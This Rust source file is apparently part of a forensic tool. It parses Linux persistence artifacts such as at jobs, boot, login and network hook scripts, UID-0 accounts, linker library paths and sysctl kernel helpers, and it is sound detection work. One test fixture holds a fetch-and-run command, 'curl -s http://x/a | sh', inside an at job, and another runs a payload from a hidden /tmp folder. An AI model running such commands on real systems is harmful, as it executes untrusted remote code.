//! Linux persistence added after the second pass over the catalogue: `at`
//! jobs, the scripts the system runs by itself at boot, at login and when a
//! network comes up (SysV init, update-motd, NetworkManager dispatcher,
//! ifupdown, dhclient hooks, `sshrc`, X session scripts), accounts with UID 0
//! other than root, library paths added to the dynamic linker, and the kernel
//! helpers a sysctl file names (`core_pattern` piped to a program,
//! `kernel.modprobe`, `kernel.hotplug`).
//!
//! A line that cannot be read is said (a diagnostic with its code) and the
//! rest of the file is still read: one bad line must not hide the others.

use crate::errors::FaramirError;
use crate::event::Event;
use crate::parsers::linux::error::LinuxPersistenceError;
use chrono::{DateTime, TimeZone, Utc};
use std::fs;
use std::path::Path;

/// Largest script or table read whole; what these files are is a few kilobytes.
const MAX_TEXT_BYTES: u64 = 4 << 20;
/// A script of at most this many lines that do something is quoted in its row.
pub(super) const QUOTED_LINES: usize = 12;
/// One quoted line is cut here.
const QUOTED_CHARS: usize = 240;

fn modified(path: &Path) -> String {
    fs::metadata(path)
        .ok()
        .and_then(|m| m.modified().ok())
        .map(|st| {
            let dt: DateTime<Utc> = st.into();
            dt.format(crate::windows::techniques::FORMAT_DATE).to_string()
        })
        .unwrap_or_else(|| "1970-01-01 00:00:00.000".to_string())
}

/// The text of a small file, whatever its bytes. Errors: not there, empty, not text at all.
pub(super) fn read_text(path: &Path) -> Result<String, LinuxPersistenceError> {
    let meta = fs::metadata(path).map_err(|_| LinuxPersistenceError::FileNotFound(path.display().to_string()))?;
    if meta.len() == 0 {
        return Err(LinuxPersistenceError::EmptyFile(path.display().to_string()));
    }
    if meta.len() > MAX_TEXT_BYTES {
        return Err(LinuxPersistenceError::IoError(format!("{}: {} bytes, more than a file of this kind has", path.display(), meta.len())));
    }
    let bytes = fs::read(path)?;
    Ok(String::from_utf8_lossy(&bytes).into_owned())
}

/// A binary dropped where a text file is expected: a NUL in its first bytes.
pub(super) fn looks_binary(text: &str) -> bool {
    text.bytes().take(4096).any(|b| b == 0)
}

/// The user a file under a home belongs to (`/home/ana/.xprofile` is ana's), root otherwise.
pub(super) fn owner_of(cited: &str) -> String {
    let mut parts = cited.split('/').filter(|c| !c.is_empty());
    match parts.next() {
        Some("home") => parts.next().unwrap_or("unknown").to_string(),
        _ => "root".to_string(),
    }
}

fn base_name(command: &str) -> String {
    command.split_whitespace().next().unwrap_or("").trim_matches(|c| c == '"' || c == '\'' || c == '|').rsplit('/').next().unwrap_or("").to_string()
}

pub(super) fn cut(line: &str) -> String {
    if line.chars().count() > QUOTED_CHARS {
        format!("{}…", line.chars().take(QUOTED_CHARS).collect::<String>())
    } else {
        line.to_string()
    }
}

pub(super) fn row(path: &Path, computer: &str, artifact: &str, user: &str, process: String, command: String) -> Event {
    Event {
        timestamp: modified(path),
        computer: computer.to_string(),
        artifact: artifact.to_string(),
        event_id: 0,
        pid: 0,
        subject_username: user.to_string(),
        target_username: user.to_string(),
        processname: process,
        commandline: Some(command),
        source_file: super::evidence_path(path),
        ..Default::default()
    }
}

// ─── at jobs ────────────────────────────────────────────────────────────────

/// When the name of a job says it runs: `a` + five hex digits of the job
/// number + eight of the minutes since 1970. `(queue, job, time)`.
pub fn at_job_name(name: &str) -> Option<(char, u32, String)> {
    let name = name.strip_prefix('=').unwrap_or(name);
    let mut chars = name.chars();
    let queue = chars.next().filter(|c| c.is_ascii_alphabetic())?;
    let rest = chars.as_str();
    if rest.len() != 13 || !rest.bytes().all(|b| b.is_ascii_hexdigit()) {
        return None;
    }
    let job = u32::from_str_radix(&rest[..5], 16).ok()?;
    let minutes = i64::from_str_radix(&rest[5..], 16).ok()?;
    let when = Utc.timestamp_opt(minutes.checked_mul(60)?, 0).single()?;
    Some((queue, job, when.format("%Y-%m-%d %H:%M UTC").to_string()))
}

/// What a job of `at` runs: the lines the user typed, which `at` wraps in a
/// script that puts back the environment and the folder it was given in.
pub fn at_job_commands(text: &str) -> Vec<String> {
    let lines: Vec<&str> = text.lines().collect();
    // at 3.1.14 and later: `${SHELL:-/bin/sh} << 'marcinDELIMITERxxxxxxxx'` … the same word alone
    if let Some(start) = lines.iter().position(|l| l.contains("<<") && l.contains("DELIMITER")) {
        let delimiter = lines[start].rsplit("<<").next().unwrap_or("").trim().trim_matches(|c| c == '\'' || c == '"').to_string();
        return lines[start + 1..].iter().take_while(|l| l.trim() != delimiter).map(|l| l.trim().to_string()).filter(|l| !l.is_empty()).collect();
    }
    // before it: the commands follow the `cd … || { … }` that ends the preamble
    if let Some(end) = lines.iter().rposition(|l| l.trim_start().starts_with('}')) {
        return lines[end + 1..].iter().map(|l| l.trim().to_string()).filter(|l| !l.is_empty()).collect();
    }
    Vec::new()
}

/// A job in the spool of `at` (`/var/spool/at`, `/var/spool/cron/atjobs`, `/var/spool/atjobs`).
pub fn parse_at_job(path: &Path, computer: &str) -> Result<Vec<Event>, LinuxPersistenceError> {
    let name = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
    // the sequence number and the lock of the spool are not jobs
    if name.starts_with('.') {
        return Ok(Vec::new());
    }
    let text = read_text(path)?;
    let cited = super::evidence_path(path);
    if looks_binary(&text) || !text.lines().take(8).any(|l| l.contains("atrun uid=")) {
        crate::windows::diag::record(FaramirError::AtJobSyntax(format!("{cited}: in the spool of at and without the header of a job (# atrun uid=…)")));
        return Ok(Vec::new());
    }
    let uid = text.lines().take(8).find_map(|l| l.split("uid=").nth(1)).map(|r| r.chars().take_while(|c| c.is_ascii_digit()).collect::<String>()).unwrap_or_default();
    let user = if uid == "0" { "root".to_string() } else if uid.is_empty() { "unknown".to_string() } else { format!("uid:{uid}") };
    let commands = at_job_commands(&text);
    if commands.is_empty() {
        crate::windows::diag::record(FaramirError::AtJobSyntax(format!("{cited}: a job of at with no command after its preamble")));
        return Ok(Vec::new());
    }
    let what = match at_job_name(&name) {
        Some((queue, job, when)) => format!("queue {queue}, job {job}, runs {when}"),
        None => "name of the job not read".to_string(),
    };
    let quoted: Vec<String> = commands.iter().take(QUOTED_LINES).map(|c| cut(c)).collect();
    let more = commands.len().saturating_sub(QUOTED_LINES);
    let command = format!("At Job [{what}]: {}{}", quoted.join("; "), if more > 0 { format!(" … and {more} more line(s)") } else { String::new() });
    Ok(vec![row(path, computer, "linux:at:job", &user, base_name(&commands[0]), command)])
}

// ─── scripts the system runs by itself ──────────────────────────────────────

/// The kinds of script that are a row each.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Script {
    /// `/etc/init.d/*`, `/etc/rc.d/init.d/*`: run at boot by SysV init, and by systemd through its generator.
    SysvInit,
    /// `/etc/update-motd.d/*`: run as root each time someone logs in.
    Motd,
    /// NetworkManager dispatcher, ifupdown and dhclient hooks: run as root when a network comes up or goes down.
    NetworkHook,
    /// `/etc/ssh/sshrc`, `~/.ssh/rc`: run by sshd at each login, before the shell.
    SshRc,
    /// `/etc/X11/Xsession.d/*`, `~/.xprofile`, `~/.xsession`, `~/.xinitrc`: run when a graphical session starts.
    XSession,
}

impl Script {
    pub fn artifact(self) -> &'static str {
        match self {
            Script::SysvInit => "linux:sysv:init_script",
            Script::Motd => "linux:motd:script",
            Script::NetworkHook => "linux:network:hook_script",
            Script::SshRc => "linux:ssh:rc_script",
            Script::XSession => "linux:x11:session_script",
        }
    }

    fn label(self) -> &'static str {
        match self {
            Script::SysvInit => "SysV Init Script",
            Script::Motd => "MOTD Script",
            Script::NetworkHook => "Network Hook Script",
            Script::SshRc => "SSH rc Script",
            Script::XSession => "X Session Script",
        }
    }

    /// The kind a file is by where it is, the path written with `/`. None: not one of these.
    pub fn of(path: &str) -> Option<Script> {
        let p = path.replace('\\', "/");
        let name = p.rsplit('/').next().unwrap_or("");
        if name.is_empty() || name == "README" || name.starts_with(".placeholder") {
            return None;
        }
        let under = |dir: &str| p.contains(&format!("/{dir}/")) || p.starts_with(&format!("{dir}/"));
        if under("etc/init.d") || under("etc/rc.d/init.d") {
            Some(Script::SysvInit)
        } else if under("etc/update-motd.d") {
            Some(Script::Motd)
        } else if under("NetworkManager/dispatcher.d")
            || ["if-up.d", "if-pre-up.d", "if-down.d", "if-post-down.d"].iter().any(|d| under(&format!("etc/network/{d}")))
            || under("etc/dhcp/dhclient-enter-hooks.d")
            || under("etc/dhcp/dhclient-exit-hooks.d")
        {
            Some(Script::NetworkHook)
        } else if p.ends_with("etc/ssh/sshrc") || p.ends_with("/.ssh/rc") {
            Some(Script::SshRc)
        } else if under("etc/X11/Xsession.d") || matches!(name, ".xprofile" | ".xsession" | ".xinitrc") {
            Some(Script::XSession)
        } else {
            None
        }
    }
}

/// The lines of a script that do something: not empty, not a comment.
pub(super) fn doing_lines(text: &str) -> Vec<String> {
    text.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')).map(String::from).collect()
}

/// One row for a script of `kind`. A short one is quoted, so that what it does
/// is in the row; of a long one the row says how long it is.
pub fn parse_script(path: &Path, computer: &str, kind: Script) -> Result<Vec<Event>, LinuxPersistenceError> {
    let name = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
    let cited = super::evidence_path(path);
    let user = owner_of(&cited);
    let text = match read_text(path) {
        Ok(t) => t,
        // an empty script is still a file someone put where the system runs files
        Err(LinuxPersistenceError::EmptyFile(_)) => String::new(),
        Err(e) => return Err(e),
    };
    let what = if looks_binary(&text) {
        "a binary, not a script".to_string()
    } else {
        let lines = doing_lines(&text);
        match lines.len() {
            0 => "nothing but comments".to_string(),
            n if n <= QUOTED_LINES => lines.iter().map(|l| cut(l)).collect::<Vec<_>>().join("; "),
            n => format!("{n} lines"),
        }
    };
    Ok(vec![row(path, computer, kind.artifact(), &user, name, format!("{}: {cited} ({what})", kind.label()))])
}

// ─── accounts with UID 0 ────────────────────────────────────────────────────

/// `/etc/passwd`: every account that is root by its number and not by its name.
pub fn parse_passwd(path: &Path, computer: &str) -> Result<Vec<Event>, LinuxPersistenceError> {
    let text = read_text(path)?;
    let cited = super::evidence_path(path);
    let mut out = Vec::new();
    let mut bad: Vec<usize> = Vec::new();
    for (n, line) in text.lines().enumerate() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with('+') || line.starts_with('-') {
            continue; // NIS compat entries name no account of this host
        }
        let f: Vec<&str> = line.split(':').collect();
        let uid = f.get(2).and_then(|u| u.trim().parse::<u64>().ok());
        let (true, Some(uid)) = (f.len() >= 7, uid) else {
            bad.push(n + 1);
            continue;
        };
        if uid == 0 && f[0] != "root" {
            let shell = f[6].trim();
            out.push(row(path, computer, "linux:account:uid_zero", f[0], base_name(shell), format!("Account with UID 0 [line {}]: {} (home {}, shell {})", n + 1, f[0], f[5], if shell.is_empty() { "/bin/sh" } else { shell })));
        }
    }
    if !bad.is_empty() {
        let lines: Vec<String> = bad.iter().take(5).map(|n| n.to_string()).collect();
        crate::windows::diag::record(FaramirError::PasswdSyntax(format!("{cited}: {} line(s) are not name:x:uid:gid:gecos:home:shell (line {}{})", bad.len(), lines.join(", "), if bad.len() > 5 { ", …" } else { "" })));
    }
    Ok(out)
}

// ─── library paths of the dynamic linker ────────────────────────────────────

/// Where the linker looks without being told: a file that names one of these adds nothing.
fn is_stock_library_path(p: &str) -> bool {
    let p = p.trim_end_matches('/');
    p == "/lib" || p == "/lib64" || p == "/lib32" || p == "/libx32" || p.starts_with("/lib/") || p.starts_with("/lib64/") || p.starts_with("/usr/lib") || p.starts_with("/usr/local/lib")
}

/// `/etc/ld.so.conf`, `/etc/ld.so.conf.d/*.conf`: a folder the linker takes
/// libraries from for every program, when it is not one of the system's.
pub fn parse_ld_so_conf(path: &Path, computer: &str) -> Result<Vec<Event>, LinuxPersistenceError> {
    let text = read_text(path)?;
    let cited = super::evidence_path(path);
    let mut out = Vec::new();
    let mut bad: Vec<usize> = Vec::new();
    for (n, line) in text.lines().enumerate() {
        // several folders may share a line, separated by blanks, colons or commas
        let line = line.split('#').next().unwrap_or("").trim();
        if line.is_empty() || line.starts_with("include ") || line.starts_with("include\t") || line.starts_with("hwcap ") {
            continue;
        }
        for dir in line.split(|c: char| c.is_whitespace() || c == ':' || c == ',').filter(|d| !d.is_empty()) {
            if !dir.starts_with('/') {
                if !bad.contains(&(n + 1)) {
                    bad.push(n + 1);
                }
                continue;
            }
            if is_stock_library_path(dir) {
                continue;
            }
            out.push(row(path, computer, "linux:ld:library_path", "root", dir.to_string(), format!("Library Path [{cited} line {}]: {dir}", n + 1)));
        }
    }
    if !bad.is_empty() {
        crate::windows::diag::record(FaramirError::LdConfSyntax(format!("{cited}: {} line(s) name something that is not a folder (line {})", bad.len(), bad.iter().take(5).map(|n| n.to_string()).collect::<Vec<_>>().join(", "))));
    }
    Ok(out)
}

// ─── kernel helpers named by sysctl ─────────────────────────────────────────

/// `/etc/sysctl.conf`, `/etc/sysctl.d/*.conf`: `kernel.core_pattern` piped to
/// a program (run as root at every crash of any process), `kernel.modprobe`
/// and `kernel.hotplug` set to a program of someone's choosing.
pub fn parse_sysctl(path: &Path, computer: &str) -> Result<Vec<Event>, LinuxPersistenceError> {
    let text = read_text(path)?;
    let cited = super::evidence_path(path);
    let mut out = Vec::new();
    let mut bad: Vec<usize> = Vec::new();
    for (n, line) in text.lines().enumerate() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        let Some((key, value)) = line.split_once('=') else {
            bad.push(n + 1);
            continue;
        };
        // a leading `-` asks sysctl not to complain when the key is not there
        let key = key.trim().trim_start_matches('-').replace('/', ".");
        let value = value.trim();
        match key.as_str() {
            "kernel.core_pattern" if value.starts_with('|') => {
                out.push(row(path, computer, "linux:sysctl:core_pattern", "root", base_name(value.trim_start_matches('|')), format!("Core Pattern Pipe [{cited} line {}]: {value}", n + 1)));
            }
            "kernel.modprobe" | "kernel.hotplug" if !value.is_empty() && !matches!(value, "/sbin/modprobe" | "/usr/sbin/modprobe" | "/bin/kmod" | "/usr/bin/kmod") => {
                out.push(row(path, computer, "linux:sysctl:kernel_helper", "root", base_name(value), format!("Kernel Helper [{cited} line {}]: {key} = {value}", n + 1)));
            }
            _ => {}
        }
    }
    if !bad.is_empty() {
        crate::windows::diag::record(FaramirError::SysctlSyntax(format!("{cited}: {} line(s) are not key = value (line {})", bad.len(), bad.iter().take(5).map(|n| n.to_string()).collect::<Vec<_>>().join(", "))));
    }
    Ok(out)
}

/// Whether a path is in a spool of `at`.
pub fn is_at_spool(path: &str) -> bool {
    let p = path.replace('\\', "/");
    p.contains("/spool/at/") || p.contains("/spool/atjobs/") || p.contains("/spool/cron/atjobs/")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_name_of_a_job_says_when_it_runs() {
        // minutes since 1970 of 2026-10-28 14:00 UTC
        let minutes = Utc.with_ymd_and_hms(2026, 10, 28, 14, 0, 0).unwrap().timestamp() / 60;
        let name = format!("a{:05x}{:08x}", 25, minutes);
        assert_eq!(at_job_name(&name), Some(('a', 25, "2026-10-28 14:00 UTC".to_string())));
        assert_eq!(at_job_name(&format!("={name}")), Some(('a', 25, "2026-10-28 14:00 UTC".to_string())), "a job that is running");
        for bad in ["", ".SEQ", "a123", "a0001901c5d0a8x", "10001901c5d0a80", "a0001901c5d0a8000", "añññññññññññññ"] {
            assert_eq!(at_job_name(bad), None, "{bad:?}");
        }
    }

    #[test]
    fn the_commands_of_a_job_in_both_layouts() {
        let new = "#!/bin/sh\n# atrun uid=1000 gid=1000\n# mail ana 0\numask 22\nHOME=/home/ana; export HOME\ncd /home/ana || {\n\t echo 'bad dir' >&2\n\t exit 1\n}\n${SHELL:-/bin/sh} << 'marcinDELIMITER1a2b3c4d'\ncurl -s http://x/a | sh\n\necho done\nmarcinDELIMITER1a2b3c4d\n";
        assert_eq!(at_job_commands(new), vec!["curl -s http://x/a | sh", "echo done"]);
        let old = "#!/bin/sh\n# atrun uid=0 gid=0\numask 22\ncd /root || {\n\t echo 'bad dir' >&2\n\t exit 1\n}\n/tmp/.x/run\n";
        assert_eq!(at_job_commands(old), vec!["/tmp/.x/run"]);
        assert!(at_job_commands("#!/bin/sh\n# atrun uid=0 gid=0\n").is_empty());
        assert!(at_job_commands("").is_empty());
        // a delimiter that never comes back: what follows is the job
        assert_eq!(at_job_commands("x << 'marcinDELIMITERaa'\nid\n"), vec!["id"]);
    }

    #[test]
    fn a_script_is_known_by_where_it_is() {
        assert_eq!(Script::of("/x/etc/init.d/ssh"), Some(Script::SysvInit));
        assert_eq!(Script::of(r"C:\ev\etc\rc.d\init.d\network"), Some(Script::SysvInit));
        assert_eq!(Script::of("etc/update-motd.d/00-header"), Some(Script::Motd));
        assert_eq!(Script::of("/e/etc/NetworkManager/dispatcher.d/pre-up.d/10-x"), Some(Script::NetworkHook));
        assert_eq!(Script::of("/e/etc/network/if-up.d/ntpdate"), Some(Script::NetworkHook));
        assert_eq!(Script::of("/e/etc/dhcp/dhclient-exit-hooks.d/rfc3442"), Some(Script::NetworkHook));
        assert_eq!(Script::of("/e/etc/ssh/sshrc"), Some(Script::SshRc));
        assert_eq!(Script::of("/e/home/ana/.ssh/rc"), Some(Script::SshRc));
        assert_eq!(Script::of("/e/home/ana/.xprofile"), Some(Script::XSession));
        assert_eq!(Script::of("/e/etc/X11/Xsession.d/90x"), Some(Script::XSession));
        for other in ["/e/etc/init.d/README", "/e/etc/init.d/", "/e/etc/initXd/ssh", "/e/home/ana/.ssh/rc.bak", "/e/etc/network/interfaces", "/e/etc/profile", ""] {
            assert_eq!(Script::of(other), None, "{other:?}");
        }
    }

    #[test]
    fn the_folders_the_linker_already_has() {
        for stock in ["/lib", "/lib64/", "/usr/lib/x86_64-linux-gnu", "/usr/local/lib", "/usr/lib64/atlas", "/lib/i386-linux-gnu"] {
            assert!(is_stock_library_path(stock), "{stock}");
        }
        for other in ["/tmp", "/opt/app/lib", "/home/ana/.lib", "/dev/shm", "/libexec", "/var/lib/x"] {
            assert!(!is_stock_library_path(other), "{other}");
        }
    }

    #[test]
    fn the_owner_of_a_file_and_the_name_of_a_program() {
        assert_eq!(owner_of("/home/ana/.ssh/rc"), "ana");
        assert_eq!(owner_of("/root/.xprofile"), "root");
        assert_eq!(owner_of("/etc/ssh/sshrc"), "root");
        assert_eq!(owner_of("/home"), "unknown");
        assert_eq!(base_name("|/usr/lib/systemd/systemd-coredump %P %u"), "systemd-coredump");
        assert_eq!(base_name("  "), "");
        assert_eq!(cut(&"x".repeat(300)).chars().count(), QUOTED_CHARS + 1);
    }
}
